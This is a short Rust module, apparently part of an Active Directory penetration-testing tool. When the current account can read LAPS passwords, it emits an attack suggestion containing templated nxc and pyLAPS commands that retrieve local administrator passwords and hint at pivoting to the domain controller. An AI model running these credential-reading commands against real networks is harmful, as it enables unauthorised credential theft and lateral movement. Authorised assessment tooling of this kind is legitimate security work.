use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // LAPS readable: current account can read local admin passwords
    if !result.laps_readable.is_empty() {
        let first_host = sh_quote(&result.laps_readable[0]);
        suggestions.push(AttackSuggestion {
            id:       "laps-readable",
            title:    "LAPS password readable - local admin credentials exposed",
            severity: "CRITICAL",
            tool:     "nxc / pyLAPS",
            command:  format!(
                "# Read LAPS passwords via CME:\nnxc smb {dc} -u <user> -p <pass> --laps\n\
                 # Or via pyLAPS (impacket):\npython3 pyLAPS.py --action get -d {domain} -u <user> -p <pass>\n\
                 # Readable computer: {host}",
                dc = dc, domain = domain, host = first_host
            ),
            why:      format!(
                "{} computer(s) have LAPS admin password readable with current credential - \
                local admin hash can pivot to DC if password reused",
                result.laps_readable.len()
            ),
        });
    }
}
